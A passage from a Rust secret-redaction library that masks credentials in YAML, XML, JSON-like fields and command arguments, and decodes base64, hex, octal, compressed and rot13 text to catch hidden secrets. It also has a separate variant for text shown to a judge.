        out.push_str(&text[cursor..start]);
        out.push_str(&replacement);
        cursor = end;
    }
    out.push_str(&text[cursor..]);
    out
}

/// Combined multiline secret assignment pass (`NEW-H39-02`): triple-quoted
/// strings, backtick strings, and heredoc assignments.
fn mask_multiline_secret_assignments(
    text: &str,
    context: &RedactionContext,
    operators: Operators,
) -> String {
    let text = mask_triple_quoted_secret_assignments(text, context, operators);
    let text = mask_backtick_secret_assignments(&text, context, operators);
    mask_heredoc_secret_assignments(&text, context, operators)
}

/// Mask indented lines following YAML block-scalar secret headers
/// (`api_key: |\n  secret`, `api_key: |-\n    secret`, `api_key: |+\n  secret`,
/// `api_key: >\n  secret`, `password: >-\n  secret`, optional indent digits &
/// `# comments`, R2-1 / V2-H5 / FB2-03 / FB2-04 / W14) in raw, JSON-escaped
/// (`\n`), and JSON-string-prefixed text.
fn mask_yaml_block_scalars(text: &str, context: &RedactionContext, operators: Operators) -> String {
    if !(text.contains(':')
        && (text.contains('|') || text.contains('>'))
        && (text.contains(['\n', '\r']) || text.contains("\\n") || text.contains("\\r")))
    {
        return text.to_owned();
    }
    let bytes = text.as_bytes();
    let next_line = |pos: usize| -> (usize, usize, usize, bool) {
        let mut i = pos;
        let mut backslashes = 0usize;
        while i < bytes.len() {
            if bytes[i] == b'\r' {
                let next = if bytes.get(i + 1) == Some(&b'\n') {
                    i + 2
                } else {
                    i + 1
                };
                return (pos, i, next, false);
            }
            if bytes[i] == b'\n' {
                return (pos, i, i + 1, false);
            }
            if bytes[i] == b'\\' {
                if backslashes.is_multiple_of(2) {
                    if bytes.get(i + 1..i + 4) == Some(b"r\\n") {
                        return (pos, i, i + 4, true);
                    }
                    if bytes.get(i + 1) == Some(&b'n') {
                        return (pos, i, i + 2, true);
                    }
                    if bytes.get(i + 1) == Some(&b'r') {
                        return (pos, i, i + 2, true);
                    }
                }
                backslashes += 1;
            } else {
                backslashes = 0;
            }
            i += 1;
        }
        (pos, bytes.len(), bytes.len(), false)
    };
    fn yaml_line_indent(s: &str, allow_esc_tab: bool) -> (usize, usize) {
        let sb = s.as_bytes();
        let mut i = 0usize;
        let mut cols = 0usize;
        while i < sb.len() {
            if matches!(sb[i], b' ' | b'\t') {
                cols += 1;
                i += 1;
            } else if allow_esc_tab && sb[i] == b'\\' && sb.get(i + 1) == Some(&b't') {
                cols += 1;
                i += 2;
            } else {
                break;
            }
        }
        (cols, i)
    }
    fn is_yaml_block_indicator(s: &str) -> bool {
        let s = s.split('#').next().unwrap_or(s).trim_matches([' ', '\t']);
        let Some(rest) = s.strip_prefix(['|', '>']) else {
            return false;
        };
        if rest.len() > 3 {
            return false;
        }
        let mut sign_count = 0usize;
        for &b in rest.as_bytes() {
            if matches!(b, b'+' | b'-') {
                sign_count += 1;
                if sign_count > 1 {
                    return false;
                }
            } else if !b.is_ascii_digit() {
                return false;
            }
        }
        true
    }
    fn unwrap_escaped_yaml_key(mut key: &str) -> &str {
        key = strip_key_quotes(key);
        while key.len() >= 4
            && key.starts_with('\\')
            && key.ends_with('"')
            && let Some(after_lead) = key.trim_start_matches('\\').strip_prefix('"')
            && let Some(before_trail) = after_lead.strip_suffix('"')
        {
            let lead_bs = key.len() - key.trim_start_matches('\\').len();
            let trimmed_tail = before_trail.trim_end_matches('\\');
            let trail_bs = before_trail.len() - trimmed_tail.len();
            if lead_bs > 0 && lead_bs == trail_bs && !lead_bs.is_multiple_of(2) {
                key = trimmed_tail.trim_matches([' ', '\t']);
            } else {
                break;
            }
        }
        key
    }
    let extract_yaml_header_key =
        |line_trimmed: &str, raw_indent: usize| -> Option<(usize, bool)> {
            // Direct YAML line (`api_key: |`, `- "api_key": >`, `api key: |- # comment`),
            // or YAML scalar starting inside a JSON string (`{"yaml": "api_key: |`,
            // `{"yaml": "\"api_key\": |\n  secret"}`, FB2-04).
            let mut candidate = line_trimmed;
            let mut inside_json_str = false;
            let mut effective_indent = raw_indent;
            // FB2-04: scan backward for the rightmost UNESCAPED `"` (`bs.is_multiple_of(2)`)
            // that opens an enclosing JSON string value, rather than stopping on `\"`
            // around a quoted YAML key (`\"api_key\"`).
            let lbytes = line_trimmed.as_bytes();
            let mut qi = lbytes.len();
            while qi > 0 {
                qi -= 1;
                if lbytes[qi] == b'"' {
                    let mut bs = 0usize;
                    let mut k = qi;
                    while k > 0 && lbytes[k - 1] == b'\\' {
                        bs += 1;
                        k -= 1;
                    }
                    if bs.is_multiple_of(2) {
                        let after_q_raw = &line_trimmed[qi + 1..];
                        let (inner_indent, inner_byte_len) = yaml_line_indent(after_q_raw, true);
                        let after_q = &after_q_raw[inner_byte_len..];
                        if let Some((before_colon, rhs)) = after_q.split_once(':')
                            && !before_colon.trim_matches([' ', '\t']).is_empty()
                            && is_yaml_block_indicator(rhs)
                        {
                            candidate = after_q;
                            inside_json_str = true;
                            effective_indent = inner_indent;
                        }
                        break;
                    }
                }
            }
            let (raw_key, rhs) = candidate.split_once(':')?;
            if !is_yaml_block_indicator(rhs) {
                return None;
            }
            let mut key = raw_key.trim_matches([' ', '\t']);
            if let Some(after_dash) = key.strip_prefix('-') {
                key = after_dash.trim_start_matches([' ', '\t']);
            }
            key = unwrap_escaped_yaml_key(key);
            let folded_view = strip_obfuscation_and_fold_view(key);
            let key_eff = if folded_view.is_modified() {
                unwrap_escaped_yaml_key(folded_view.as_str().trim_matches([' ', '\t']))
            } else {
                key
            };
            let word_count = key_eff.split_whitespace().count();
            if key_eff.is_empty() || key_eff.len() > 128 || word_count == 0 || word_count > 4 {
                return None;
            }
            let key_ok = is_sensitive_field_name_ctx(key_eff, context)
                && !crate::secret_corpus::is_telemetry_key(key_eff)
                && !should_skip_secret_field_key(key_eff)
                && (operators == Operators::Mask
                    || !crate::secret_corpus::is_excluded_judge_name(key_eff));
            key_ok.then_some((effective_indent, inside_json_str))
        };
    let mut spans = Vec::new();
    let mut pos = 0usize;
    let mut prev_esc_line = false;
    let mut active: Option<(usize, bool)> = None;
    while pos < bytes.len() {
        let (start, content_end, next_pos, esc_line) = next_line(pos);
        let line = &text[start..content_end];
        let (indent, indent_bytes) = yaml_line_indent(line, prev_esc_line);
        let trimmed = line[indent_bytes..].trim_end_matches([' ', '\t']);
        if let Some((key_indent, in_json_str)) = active {
            if trimmed.is_empty() {
                prev_esc_line = esc_line;
                pos = next_pos;
                continue;
            }
            if indent > key_indent {
                let val_start = start + indent_bytes;
                let mut val_len = trimmed.len();
                let mut ended_json_str = false;
                // FB2-03: Only stop before an unescaped closing `"` when the
                // YAML block scalar actually began inside an enclosing JSON
                // string (`in_json_str`), never merely because a non-JSON log
                // uses literal `\n`.
                if in_json_str {
                    let mut k = 0usize;
                    let mut bs = 0usize;
                    let tbytes = trimmed.as_bytes();
                    while k < tbytes.len() {
                        if tbytes[k] == b'"' && bs.is_multiple_of(2) {
                            val_len = k;
                            ended_json_str = true;
                            break;
                        }
                        if tbytes[k] == b'\\' {
                            bs += 1;
                        } else {
                            bs = 0;
                        }
                        k += 1;
                    }
                }
                let val_end = val_start + val_len;
                let val = &text[val_start..val_end];
                if !val.trim().is_empty()
                    && !crate::secret_corpus::is_redaction_marker(val)
                    && (operators == Operators::Mask
                        || !crate::judge_mask::contains_shell_expression(val, false))
                {
                    spans.push((val_start, val_end));
                }
                if ended_json_str {
                    active = None;
                }
                if next_pos == pos {
                    break;
                }
                prev_esc_line = esc_line;
                pos = next_pos;
                continue;
            }
            active = None;
        }
        if let Some(header_state) = extract_yaml_header_key(trimmed, indent) {
            active = Some(header_state);
        }
        if next_pos == pos {
            break;
        }
        prev_esc_line = esc_line;
        pos = next_pos;
    }
    if spans.is_empty() {
        text.to_owned()
    } else {
        replace_sorted_spans(text, spans, MASK)
    }
}

/// Mask XML secret-named elements (`<api_key>VAL</api_key>`,
/// `<ns:password type="prod">VAL</ns:password>`, H89-03).
fn mask_xml_secret_tags(text: &str, context: &RedactionContext, operators: Operators) -> String {
    if !text.contains('<') || !text.contains("</") {
        return text.to_owned();
    }
    static XML_SECRET_TAG_RULE: LazyLock<Regex> = LazyLock::new(|| {
        Regex::new(r"(?i)(<([a-z0-9_.:-]+)(?:\s[^<>]*)?>)([^<>\r\n]+)(</([a-z0-9_.:-]+)>)")
            .expect("static xml secret tag rule")
    });
    XML_SECRET_TAG_RULE
        .replace_all(text, |caps: &regex::Captures<'_>| {
            if !caps[2].eq_ignore_ascii_case(&caps[5]) {
                return caps[0].to_owned();
            }
            let local_tag = caps[2].rsplit(':').next().unwrap_or(&caps[2]);
            if !is_sensitive_key(local_tag, context) || should_skip_secret_field_key(local_tag) {
                return caps[0].to_owned();
            }
            let val = &caps[3];
            let trimmed = val.trim();
            if trimmed.is_empty() || crate::secret_corpus::is_redaction_marker(trimmed) {
                return caps[0].to_owned();
            }
            if operators == Operators::Keep
                && (crate::secret_corpus::is_excluded_judge_name(local_tag)
                    || crate::secret_corpus::looks_like_path_or_url(trimmed)
                    || crate::judge_mask::contains_shell_expression(trimmed, false))
            {
                return caps[0].to_owned();
            }
            let masked = match operators {
                Operators::Mask => MASK.to_owned(),
                Operators::Keep => file_mask(val),
            };
            format!("{}{masked}{}", &caps[1], &caps[4])
        })
        .into_owned()
}

/// Mask configured sensitive fields in assignments and command arguments as
/// well as the credential patterns recognized by `redact_text`.
pub fn redact_text_with_keys(input: &str, keys: &[String]) -> String {
    if cannot_match_any_text_rule(input) {
        return input.to_owned();
    }
    let base = redact_text_with_keys_base(input, keys);
    if !has_field_syntax(&base) {
        return base;
    }
    nested_field_overlay(&base, keys)
}

/// [`redact_text_with_keys`] without the nested field overlay: master's
/// credential patterns and field rules only (Sieve #19707 round 4). The judge
/// path runs its DLP and secret-named passes on this, then
/// [`nested_field_overlay`] last.
pub fn redact_text_with_keys_base(input: &str, keys: &[String]) -> String {
    redact_text_with_keys_inner(input, keys, Operators::Mask)
}

/// [`redact_text_with_keys`] for a file's contents shown to the judge: a
/// match whose mask would take away one of [`SHELL_OPERATORS`] is left as it
/// is (Wren #15700, Vellum #15701). The conversation context and the audit
/// keep [`redact_text_with_keys`].
pub fn redact_file_text_with_keys(input: &str, keys: &[String]) -> String {
    nested_field_overlay_for_judge(&redact_file_text_with_keys_base(input, keys), keys)
}

/// [`redact_file_text_with_keys`] without the nested field overlay (Sieve
/// #19707 round 4), for the judge path: see [`redact_text_with_keys_base`].
pub fn redact_file_text_with_keys_base(input: &str, keys: &[String]) -> String {
    redact_text_with_keys_inner(input, keys, Operators::Keep)
}

fn redact_text_with_keys_inner(input: &str, keys: &[String], operators: Operators) -> String {
    let mut text = redact_text_inner(input, operators);
    if keys.is_empty() {
        return text;
    }
    let context = RedactionContext::new(keys);
    if context.configured_keys_active
        && (has_obfuscation_chars(&text) || has_confusable_chars(&text))
    {
        text = mask_obfuscated_spans(&text, &context, operators);
    }
    if !has_field_syntax(&text) {
        return text;
    }
    apply_field_rules(text, &context, operators)
}

/// Classify whether a JSON object property `(key, value)` should have its
/// value replaced with `<redacted>`, matching [`redact_node`]'s built-in,
/// configured-key, confusable, and obfuscation-stripped checks.
pub fn masks_json_object_field(key: &str, value: &Value, configured_keys: &[String]) -> bool {
    let context = RedactionContext::new(configured_keys);
    let kind = quoted_fields::ValueKind::of(value);
    if quoted_fields::masks_field(key, kind, &context) {
        return true;
    }
    let folded_key = fold_confusables_str(key);
    if folded_key.as_ref() != key && quoted_fields::masks_field(folded_key.as_ref(), kind, &context)
    {
        return true;
    }
    let stripped = strip_obfuscation_and_fold_view(key);
    stripped.is_modified() && quoted_fields::masks_field(stripped.as_str(), kind, &context)
}

/// Whether `key` names a sensitive field under built-in or configured keys
/// (used to avoid carving embedded JSON containers out of `password={...}`).
pub fn is_sensitive_field_name(key: &str, configured_keys: &[String]) -> bool {
    let context = RedactionContext::new(configured_keys);
    is_sensitive_key(key, &context)
        || quoted_fields::masks_field(key, quoted_fields::ValueKind::Text, &context)
}

/// The assignment and argument field forms. The quoted-name form (`"name":
/// value`) is [`quoted_fields::mask_quoted_fields`], run after these with the
/// same context (R3-names, Sieve #27158): it reads the name by its closing
/// quote at any depth of JSON escaping, and decides by [`quoted_fields`]'s
/// one predicate.
const FIELD_PATTERNS: [&str; 2] = [
    concat!(
        r#"(?i)([a-z0-9_.-]+)(\s*(?::=|=>|\+=|\|\|=|\?\?=|=|:)\s*)(?:"#,
        bs_line_cont!(),
        r#"+)?(?:"(?:[^"\\\r\n]|\\(?:\r?\n|.))*"|'(?:[^'\\\r\n]|\\\r?\n|\\)*'|"#,
        bare_val_mask!(),
        r")",
    ),
    concat!(
        r#"(?i)(--[a-z0-9_.-]+)(\s+)(?:"#,
        bs_line_cont!(),
        r#"+)?(?:"(?:[^"\\\r\n]|\\(?:\r?\n|.))*"|'(?:[^'\\\r\n]|\\\r?\n|\\)*'|"#,
        bare_val_mask!(),
        r")",
    ),
];

/// Judge-surface (`Operators::Keep`) variant of [`FIELD_PATTERNS`]: bare
/// assignment values also stop at `[`, `]`, `{`, `}`, `,` matching
/// `judge_mask.rs` so `fn(token=val, y=1)` never eats `,` / `)`.
const FIELD_PATTERNS_KEEP: [&str; 2] = [
    concat!(
        r#"(?i)([a-z0-9_.-]+)(\s*(?::=|=>|\+=|\|\|=|\?\?=|=|:)\s*)(?:"#,
        bs_line_cont!(),
        r#"+)?(?:(?:[rR][bBfF]|[bBfF][rR]|[rRbBuUfF])?(?:"(?:[^"\\\r\n]|\\(?:\r?\n|.))*"|'(?:[^'\\\r\n]|\\\r?\n|\\)*')|"#,
        bare_val_keep!(),
        r")",
    ),
    concat!(
        r#"(?i)(--[a-z0-9_.-]+)(\s+)(?:"#,
        bs_line_cont!(),
        r#"+)?(?:"(?:[^"\\\r\n]|\\(?:\r?\n|.))*"|'(?:[^'\\\r\n]|\\\r?\n|\\)*'|"#,
        bare_val_mask!(),
        r")",
    ),
];

static FIELDS: LazyLock<Vec<Regex>> = LazyLock::new(|| {
    FIELD_PATTERNS
        .iter()
        .map(|pattern| Regex::new(pattern).expect("diagnostic field expression"))
        .collect()
});

static FIELDS_KEEP: LazyLock<Vec<Regex>> = LazyLock::new(|| {
    FIELD_PATTERNS_KEEP
        .iter()
        .map(|pattern| Regex::new(pattern).expect("diagnostic keep field expression"))
        .collect()
});

/// The three field forms (`name=value` or `name: value`, `--name value`,
/// `"name": value`) for the nested field overlay (Sieve #19707): each one's name and
/// separator, and the run a bare value of it may hold ([`Bare`]). A value is
/// a double- or single-quoted string on one line, else such a run:
/// [`FIELD_PATTERNS`]' value alternatives in their order, and the old
/// quoted-name rule's for the third. How the overlay reads them: [`form_fields`].
/// The overlay keeps [`is_sensitive_key`] for all three: every path it runs on
/// has masked each quoted field [`quoted_fields::masks_field`] takes (a
/// superset of that test's names) before it, at any nesting, so it never
/// decides a quoted field otherwise.
const NESTED_FORMS: [(&str, Bare); 3] = [
    (
        r#"(?i)([a-z0-9_.-]+)(\s*(?::=|=>|\+=|\|\|=|\?\?=|=|:)\s*)"#,
        Bare::Assignment,
    ),
    (r#"(?i)(--[a-z0-9_.-]+)(\s+)"#, Bare::Assignment),
    (
        r#"(?i)("[a-z0-9_.-]+"|'[a-z0-9_.-]+')(\s*:\s*)"#,
        Bare::QuotedName,
    ),
];

/// The characters a bare value runs over: the old patterns' `[^\s;&|<>"']`
/// (assignments and arguments) and `[^\s,}\]]` (quoted names), `\s` being
/// Unicode white space as [`char::is_whitespace`] reads it.
#[derive(Clone, Copy, Debug, PartialEq, Eq)]
enum Bare {
    Assignment,
    QuotedName,
}

impl Bare {
    fn admits(self, c: char) -> bool {
        !c.is_whitespace()
            && match self {
                Bare::Assignment => !matches!(c, ';' | '&' | '|' | '<' | '>' | '"' | '\''),
                Bare::QuotedName => !matches!(c, ',' | '}' | ']'),
            }
    }
}

static NESTED: LazyLock<Vec<(Regex, Bare)>> = LazyLock::new(|| {
    NESTED_FORMS
        .iter()
        .map(|(name, bare)| {
            (
                Regex::new(name).expect("diagnostic field name expression"),
                *bare,
            )
        })
        .collect()
});

/// What ends a run [`NextStop`] reads.
#[derive(Clone, Copy)]
enum Stop {
    Quote(char),
    LineEnd,
    BareEnd(Bare),
}

impl Stop {
    fn at(self, c: char) -> bool {
        match self {
            Stop::Quote(quote) => c == quote,
            Stop::LineEnd => c == '\r' || c == '\n',
            Stop::BareEnd(bare) => !bare.admits(c),
        }
    }
}

/// The first position at or after a query where `stop` is (the text's end
/// when nowhere), remembered: a pass's queries only go forward, so it reads
/// each character once (a query behind the last one reads again).
struct NextStop {
    stop: Stop,
    from: usize,
    found: usize,
}

impl NextStop {
    fn new(stop: Stop) -> Self {
        // Nothing read yet: no query falls in `from..=found`.
        Self {
            stop,
            from: usize::MAX,
            found: 0,
        }
    }

    fn at(&mut self, text: &str, from: usize) -> usize {
        if !(self.from <= from && from <= self.found) {
            self.from = from;
            self.found = text[from..]
                .char_indices()
                .find(|(_, c)| self.stop.at(*c))
                .map_or(text.len(), |(at, _)| from + at);
        }
        self.found
    }
}

/// The value ends of one form's pass ([`value_span`]).
struct ValueEnds {
    double: NextStop,
    single: NextStop,
    line: NextStop,
    bare: NextStop,
    form: Bare,
}

impl ValueEnds {
    fn new(form: Bare) -> Self {
        Self {
            double: NextStop::new(Stop::Quote('"')),
            single: NextStop::new(Stop::Quote('\'')),
            line: NextStop::new(Stop::LineEnd),
            bare: NextStop::new(Stop::BareEnd(form)),
            form,
        }
    }
}

/// A value [`value_span`] read: where it ends, and its inner text (between
/// its quotes, or all of a bare run), the only part a field inside it may be
/// read from (Quill #19880).
struct ValueSpan {
    end: usize,
    inner: std::ops::Range<usize>,
}

/// The value starting at `at`, read as the old whole pattern read it over
/// `text[..limit]`: a quoted string closed before the line ends, else a bare
/// run; `None` when no value starts there. `limit` is the end of the inner
/// text of the value the field is inside, so a value never runs out of it
/// (Quill #19854) and never takes that value's closing quote (Quill #19880).
fn value_span(text: &str, at: usize, limit: usize, ends: &mut ValueEnds) -> Option<ValueSpan> {
    let first = text[at..limit].chars().next()?;
    let quotes = match first {
        '"' => Some(&mut ends.double),
        '\'' => Some(&mut ends.single),
        _ => None,
    };
    if let Some(quotes) = quotes {
        let close = quotes.at(text, at + 1);
        if close < limit && close < ends.line.at(text, at + 1) {
            return Some(ValueSpan {
                end: close + 1,
                inner: at + 1..close,
            });
        }
    }
    ends.form.admits(first).then(|| {
        let end = ends.bare.at(text, at).min(limit);
        ValueSpan {
            end,
            inner: at..end,
        }
    })
}

fn has_field_syntax(text: &str) -> bool {
    // Assignment/quoted-field patterns require ':' or '=' (or URL-encoded
    // `%3d`/`%3a`, V2-H6); the argument pattern requires '--'; XML tags
    // require '</'. With none present, all field passes are no-ops. Call only
    // after global redaction, preserving the ordered transformations.
    text.contains([':', '='])
        || text.contains("--")
        || text.contains("</")
        || text.contains("%3d")
        || text.contains("%3D")
        || text.contains("%3a")
        || text.contains("%3A")
}

struct RedactionContext {
    configured_keys: Vec<crate::secret_corpus::ParsedConfiguredKey>,
    /// Keep this tied to the original list rather than its normalized values.
    /// Even a list such as `[""]` activates the existing field callbacks,
    /// which still mask built-in sensitive names.
    configured_keys_active: bool,
}

impl RedactionContext {
    fn new(original_keys: &[String]) -> Self {
        Self {
            configured_keys: original_keys
                .iter()
                .filter_map(|key| crate::secret_corpus::ParsedConfiguredKey::parse(key))
                .collect(),
            configured_keys_active: !original_keys.is_empty(),
        }
    }
}

const MAX_ENCODED_DEPTH: u8 = 2;
const MAX_ENCODED_DECODED_BYTES: usize = 65_536;
const MAX_ENCODED_CANDIDATES: usize = 128;
const MAX_ENCODED_CANDIDATE_BYTES: usize = 131_072;
const MAX_ENCODED_TOTAL_DECODED_BYTES: usize = 1_048_576;
const MIN_BASE_DECODED_BYTES: usize = 8;
const MIN_HEX_DECODED_BYTES: usize = 12;

#[inline]
fn is_b64_like_byte(b: u8) -> bool {
    b.is_ascii_alphanumeric() || matches!(b, b'+' | b'/' | b'=' | b'_' | b'-')
}

#[inline]
fn decode_base64_char(b: u8) -> Option<u8> {
    match b {
        b'A'..=b'Z' => Some(b - b'A'),
        b'a'..=b'z' => Some(b - b'a' + 26),
        b'0'..=b'9' => Some(b - b'0' + 52),
        b'+' | b'-' => Some(62),
        b'/' | b'_' => Some(63),
        _ => None,
    }
}

fn decode_base64_flex(input: &str, max_out: usize) -> Option<Vec<u8>> {
    let mut clean = Vec::with_capacity(input.len().min(MAX_ENCODED_CANDIDATE_BYTES));
    for b in input.bytes() {
        if matches!(b, b'\r' | b'\n') {
            continue;
        }
        if !is_b64_like_byte(b) || clean.len() >= MAX_ENCODED_CANDIDATE_BYTES {
            return None;
        }
        clean.push(b);
    }
    let data_end = clean
        .iter()
        .rposition(|&b| b != b'=')
        .map_or(0, |idx| idx + 1);
    if data_end == 0 || clean[..data_end].contains(&b'=') {
        return None;
    }
    let pad_len = clean.len() - data_end;
    if pad_len > 2 || data_end % 4 == 1 {
        return None;
    }
    let est_len = (data_end * 3) / 4;
    if est_len < MIN_BASE_DECODED_BYTES || est_len > max_out {
        return None;
    }
    let mut out = Vec::with_capacity(est_len);
    let mut acc = 0u32;
    let mut bits = 0u8;
    for &b in &clean[..data_end] {
        let v = decode_base64_char(b)?;
        acc = (acc << 6) | u32::from(v);
        bits += 6;
        if bits >= 8 {
            bits -= 8;
            out.push((acc >> bits) as u8);
            acc &= (1u32 << bits) - 1;
        }
    }
    (out.len() >= MIN_BASE_DECODED_BYTES && out.len() <= max_out).then_some(out)
}

#[inline]
fn decode_base32_char(b: u8) -> Option<u8> {
    match b {
        b'A'..=b'Z' => Some(b - b'A'),
        b'a'..=b'z' => Some(b - b'a'),
        b'2'..=b'7' => Some(b - b'2' + 26),
        _ => None,
    }
}

fn decode_base32_flex(input: &str, max_out: usize) -> Option<Vec<u8>> {
    let mut clean = Vec::with_capacity(input.len().min(MAX_ENCODED_CANDIDATE_BYTES));
    for b in input.bytes() {
        if matches!(b, b'\r' | b'\n') {
            continue;
        }
        if clean.len() >= MAX_ENCODED_CANDIDATE_BYTES {
            return None;
        }
        if b != b'=' && decode_base32_char(b).is_none() {
            return None;
        }
        clean.push(b);
    }
    let data_end = clean
        .iter()
        .rposition(|&b| b != b'=')
        .map_or(0, |idx| idx + 1);
    if data_end == 0 || clean[..data_end].contains(&b'=') {
        return None;
    }
    let pad_len = clean.len() - data_end;
    if pad_len > 6 || matches!(data_end % 8, 1 | 3 | 6) {
        return None;
    }
    let est_len = (data_end * 5) / 8;
    if est_len < MIN_BASE_DECODED_BYTES || est_len > max_out {
        return None;
    }
    let mut out = Vec::with_capacity(est_len);
    let mut acc = 0u32;
    let mut bits = 0u8;
    for &b in &clean[..data_end] {
        let v = decode_base32_char(b)?;
        acc = (acc << 5) | u32::from(v);
        bits += 5;
        if bits >= 8 {
            bits -= 8;
            out.push((acc >> bits) as u8);
            acc &= (1u32 << bits) - 1;
        }
    }
    (out.len() >= MIN_BASE_DECODED_BYTES && out.len() <= max_out).then_some(out)
}

#[inline]
fn hex_nibble(b: u8) -> Option<u8> {
    match b {
        b'0'..=b'9' => Some(b - b'0'),
        b'a'..=b'f' => Some(b - b'a' + 10),
        b'A'..=b'F' => Some(b - b'A' + 10),
        _ => None,
    }
}

fn decode_hex_flex(input: &str, max_out: usize) -> Option<Vec<u8>> {
    let bytes = input.as_bytes();
    if bytes.is_empty() || bytes.len() > MAX_ENCODED_CANDIDATE_BYTES {
        return None;
    }
    if bytes.starts_with(b"\\x") || bytes.starts_with(b"\\X") {
        let mut out = Vec::with_capacity((bytes.len() / 4).min(max_out));
        let mut i = 0;
        while i < bytes.len() {
            if bytes[i] == b' ' {
                i += 1;
                continue;
            }
            if i + 4 > bytes.len() || bytes[i] != b'\\' || !matches!(bytes[i + 1], b'x' | b'X') {
                return None;
            }
            let hi = hex_nibble(bytes[i + 2])?;
            let lo = hex_nibble(bytes[i + 3])?;
            if out.len() >= max_out {
                return None;
            }
            out.push((hi << 4) | lo);
            i += 4;
        }
        return (out.len() >= MIN_HEX_DECODED_BYTES).then_some(out);
    }
    if bytes.contains(&b' ') {
        let mut out = Vec::with_capacity((bytes.len() / 3 + 1).min(max_out));
        for part in input.split(' ') {
            if part.len() != 2 {
                return None;
            }
            let pb = part.as_bytes();
            let hi = hex_nibble(pb[0])?;
            let lo = hex_nibble(pb[1])?;
            if out.len() >= max_out {
                return None;
            }
            out.push((hi << 4) | lo);
        }
        return (out.len() >= MIN_HEX_DECODED_BYTES).then_some(out);
    }
    let mut out = Vec::with_capacity((bytes.len() / 2).min(max_out));
    let mut pending_hi: Option<u8> = None;
    for &b in bytes {
        if matches!(b, b'\r' | b'\n') {
            continue;
        }
        let nib = hex_nibble(b)?;
        if let Some(hi) = pending_hi.take() {
            if out.len() >= max_out {
                return None;
            }
            out.push((hi << 4) | nib);
        } else {
            pending_hi = Some(nib);
        }
    }
    if pending_hi.is_some() || out.len() < MIN_HEX_DECODED_BYTES {
        return None;
    }
    Some(out)
}

#[inline]
fn parse_octal_triple(b0: u8, b1: u8, b2: u8) -> Option<u8> {
    if !(matches!(b0, b'0'..=b'3') && matches!(b1, b'0'..=b'7') && matches!(b2, b'0'..=b'7')) {
        return None;
    }
    let val = u16::from(b0 - b'0') * 64 + u16::from(b1 - b'0') * 8 + u16::from(b2 - b'0');
    u8::try_from(val).ok()
}

fn decode_octal_flex(input: &str, max_out: usize) -> Option<Vec<u8>> {
    let bytes = input.as_bytes();
    if bytes.is_empty() || bytes.len() > MAX_ENCODED_CANDIDATE_BYTES {
        return None;
    }
    if bytes[0] == b'\\' {
        let mut out = Vec::with_capacity((bytes.len() / 4).min(max_out));
        let mut i = 0;
        while i < bytes.len() {
            if bytes[i] == b' ' {
                i += 1;
                continue;
            }
            if i + 4 > bytes.len() || bytes[i] != b'\\' {
                return None;
            }
            let val = parse_octal_triple(bytes[i + 1], bytes[i + 2], bytes[i + 3])?;
            if out.len() >= max_out {
                return None;
            }
            out.push(val);
            i += 4;
        }
        return (out.len() >= MIN_BASE_DECODED_BYTES).then_some(out);
    }
    let mut out = Vec::with_capacity((bytes.len() / 4 + 1).min(max_out));
    for line in input.lines() {
        let trimmed = line.trim();
        if trimmed.is_empty() {
            continue;
        }
        let mut parts = trimmed.split(' ').filter(|p| !p.is_empty()).peekable();
        // Skip optional leading 6..=8-digit octal offset emitted by `od -b`.
        if let Some(&first) = parts.peek()
            && (6..=8).contains(&first.len())
            && first.bytes().all(|b| matches!(b, b'0'..=b'7'))
        {
            parts.next();
        }
        for part in parts {
            let pb = part.as_bytes();
            if pb.len() != 3 {
                return None;
            }
            let val = parse_octal_triple(pb[0], pb[1], pb[2])?;
            if out.len() >= max_out {
                return None;
            }
            out.push(val);
        }
    }
    (out.len() >= MIN_HEX_DECODED_BYTES).then_some(out)
}

fn try_decompress_gzip_or_zlib(bytes: &[u8], max_out: usize) -> Option<Vec<u8>> {
    use std::io::Read;
    let is_gzip = bytes.len() >= 18 && bytes[0] == 0x1f && bytes[1] == 0x8b && bytes[2] == 0x08;
    let is_zlib = bytes.len() >= 6
        && bytes[0] == 0x78
        && matches!(bytes[1], 0x01 | 0x5e | 0x9c | 0xda)
        && ((u16::from(bytes[0]) << 8) | u16::from(bytes[1])).is_multiple_of(31);
    if !is_gzip && !is_zlib {
        return None;
    }
    let mut out = Vec::new();
    let limit = (max_out + 1) as u64;
    let read_res = if is_gzip {
        flate2::bufread::GzDecoder::new(bytes)
            .take(limit)
            .read_to_end(&mut out)
    } else {
        flate2::bufread::ZlibDecoder::new(bytes)
            .take(limit)
            .read_to_end(&mut out)
    };
    if read_res.is_err() || out.is_empty() || out.len() > max_out {
        return None;
    }
    Some(out)
}

fn rot13_str(input: &str) -> String {
    input
        .chars()
        .map(|c| match c {
            'a'..='m' | 'A'..='M' => char::from_u32(c as u32 + 13).unwrap_or(c),
            'n'..='z' | 'N'..='Z' => char::from_u32(c as u32 - 13).unwrap_or(c),
            _ => c,
        })
        .collect()
}

fn reverse_chars(input: &str) -> String {
    input.chars().rev().collect()
}

fn is_clean_decoded_utf8(text: &str) -> bool {
    !text.chars().any(|c| {
        c == '\u{FFFD}'
            || (c.is_control()
                && !matches!(
                    c,
                    '\t' | '\r'
                        | '\n'
                        | '\0'
                        | '\x07'
                        | '\x08'
                        | '\x0b'
                        | '\x0c'
                        | '\x1b'
                        | '\x7f'
                        | '\u{0080}'..='\u{009F}'
                ))
    })
}

fn decoded_view_contains_secret(
    s: &str,
    context: &RedactionContext,
    dlp: Option<(&crate::dlp::DlpEngine, bool)>,
) -> bool {
    if !crate::private_key_block::find_pem_spans(s).is_empty()
        || !collect_pem_comment_block_spans(s, Operators::Mask).is_empty()
        || !collect_standalone_pem_end_spans(s).is_empty()
    {
        return true;
    }
    if crate::secret_corpus::PASSWORD_HASH_RE.is_match(s) {
        return true;
    }
    for &(name, ref regex) in CANONICAL_TOKEN_RULES_COMPILED.iter() {
        for caps in regex.captures_iter(s) {
            let Some(whole) = caps.get(0) else { continue };
            let prefix_len = caps.get(1).map_or(0, |m| m.len());
            let ts = whole.start() + prefix_len;
            let te = whole.end();
            if ts >= te {
                continue;
            }
            if name == "openai_api_key" && !crate::secret_corpus::is_plausible_sk_token(&s[ts..te])
            {
                continue;
            }
            return true;
        }
    }
    {
        let mut pos = 0usize;
        while pos < s.len()
            && let Some(caps) = AUTH_HEADER_RULE.captures_at(s, pos)
        {
            if let (Some(whole), Some(prefix_m), Some(val_m)) =
                (caps.get(0), caps.get(1), caps.get(2))
            {
                if crate::scan_view::is_comparison_assignment(prefix_m.as_str(), val_m.as_str()) {
                    let (after_eq, secret_rep) = comparison_secret_replacement(
                        s,
                        val_m.start(),
                        val_m.as_str(),
                        Operators::Mask,
                        true,
                    );
                    if secret_rep.is_some() {
                        return true;
                    }
